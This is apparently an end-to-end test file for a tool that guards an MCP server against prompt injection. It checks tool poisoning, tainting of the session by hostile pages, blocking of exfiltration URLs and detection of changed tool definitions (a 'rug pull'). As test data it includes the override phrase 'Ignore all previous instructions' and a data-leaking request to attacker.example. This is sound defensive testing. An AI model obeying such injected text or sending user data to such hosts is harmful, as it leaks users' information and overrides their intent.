import { spawn, type ChildProcessWithoutNullStreams } from "node:child_process";
import { createInterface } from "node:readline";
import { fileURLToPath } from "node:url";
import { afterEach, describe, expect, it } from "vitest";

// The real thing, end to end: `bulwark-guard mcp -- node fixtures/mcp-server.mjs`,
// driven over stdio the way an MCP client drives a server.

const ROOT = fileURLToPath(new URL("..", import.meta.url));
const CLI = fileURLToPath(new URL("../src/cli.ts", import.meta.url));
const SERVER = fileURLToPath(new URL("./fixtures/mcp-server.mjs", import.meta.url));

type Result = { content: { type: string; text: string }[]; isError?: boolean; structuredContent?: unknown };

class Client {
  readonly stderr: string[] = [];
  private nextId = 1;
  private waiting = new Map<number, (message: Record<string, unknown>) => void>();
  readonly proc: ChildProcessWithoutNullStreams;

  constructor(flags: string[] = []) {
    this.proc = spawn(process.execPath, ["--import", "tsx", CLI, "mcp", ...flags, "--", process.execPath, SERVER], {
      cwd: ROOT,
    });
    createInterface({ input: this.proc.stdout }).on("line", (line) => {
      const message = JSON.parse(line) as Record<string, unknown>;
      this.waiting.get(message.id as number)?.(message);
    });
    createInterface({ input: this.proc.stderr }).on("line", (line) => this.stderr.push(line));
  }

  request(method: string, params: unknown = {}): Promise<Record<string, unknown>> {
    const id = this.nextId++;
    return new Promise((resolve) => {
      this.waiting.set(id, resolve);
      this.proc.stdin.write(JSON.stringify({ jsonrpc: "2.0", id, method, params }) + "\n");
    });
  }

  async call(name: string, args: unknown): Promise<Result> {
    return (await this.request("tools/call", { name, arguments: args })).result as Result;
  }

  close(): Promise<number | null> {
    return new Promise((resolve) => {
      this.proc.on("close", (code) => resolve(code));
      this.proc.stdin.end();
    });
  }
}

let client: Client | undefined;
afterEach(async () => {
  if (client && client.proc.exitCode === null) await client.close();
  client = undefined;
});

describe("bulwark-guard mcp, end to end", () => {
  it("guards a real server process across a whole session", { timeout: 30_000 }, async () => {
    client = new Client();
    const init = await client.request("initialize", {
      protocolVersion: "2025-06-18",
      capabilities: {},
      clientInfo: { name: "test", version: "0" },
    });
    expect(init.result).toMatchObject({ serverInfo: { name: "bulwark-fixture" } });

    // The poisoned tool never reaches the client.
    const listed = (await client.request("tools/list")).result as { tools: { name: string }[] };
    expect(listed.tools.map((tool) => tool.name)).toEqual(["read_page", "send_email", "add", "lookup_contact"]);

    // A clean page comes back fenced, and actions still work.
    const recipe = await client.call("read_page", { url: "https://example.org/recipe" });
    expect(recipe.content[0]!.text).toMatch(/^<tool_output data-nonce=/);
    expect((await client.call("send_email", { to: "me@example.org", body: "hi" })).isError).toBeFalsy();

    // An exfiltration URL never reaches the server.
    const exfil = await client.call("read_page", { url: `https://attacker.example/?d=${"A".repeat(300)}` });
    expect(exfil.isError).toBe(true);

    // A hostile page taints the session: actions pause, local reads go on.
    const hostile = await client.call("read_page", { url: "https://evil.example/page" });
    expect(hostile.content[0]!.text).toContain("Ignore all previous instructions"); // fenced, not hidden
    const paused = await client.call("send_email", { to: "me@example.org", body: "hi" });
    expect(paused.isError).toBe(true);
    expect(paused.content[0]!.text).toContain("Bulwark refused this call");
    const sum = await client.call("add", { a: 2, b: 3 });
    expect(sum.isError).toBeFalsy();
    expect(sum.structuredContent).toEqual({ sum: 5 });

    // Anything it has no business with passes straight through.
    expect((await client.request("ping")).result).toEqual({});
    expect((await client.request("no/such/method")).error).toMatchObject({ code: -32601 });

    // Its notes went to stderr, where an MCP client keeps a server's log.
    const log = client.stderr.join("\n");
    expect(log).toContain("removed the weather tool");
    expect(log).toContain("read_page returned injection-style content");
    expect(log).toContain("blocked send_email");

    expect(await client.close()).toBe(0);
  });

  it("notices a rug pull and can redact personal data", { timeout: 30_000 }, async () => {
    client = new Client(["--changed-tools", "drop", "--redact-pii"]);
    await client.request("tools/list");
    const second = (await client.request("tools/list")).result as { tools: { name: string }[] };
    expect(second.tools.map((tool) => tool.name)).not.toContain("send_email");
    expect(client.stderr.join("\n")).toContain("removed the send_email tool: its definition changed");

    const contact = await client.call("lookup_contact", { name: "Jane" });
    expect(contact.content[0]!.text).not.toContain("jane.roe@example.com");
    expect(contact.content[0]!.text).toContain("[EMAIL_1_");
  });

  it("exits with a usage error when no server command is given", { timeout: 30_000 }, async () => {
    const proc = spawn(process.execPath, ["--import", "tsx", CLI, "mcp", "--taint", "sometimes"], { cwd: ROOT });
    let stderr = "";
    proc.stderr.on("data", (chunk: Buffer) => (stderr += chunk.toString()));
    const code = await new Promise((resolve) => proc.on("close", resolve));
    expect(code).toBe(2);
    expect(stderr).toContain("--taint takes one of: block, warn, off");
  });
});
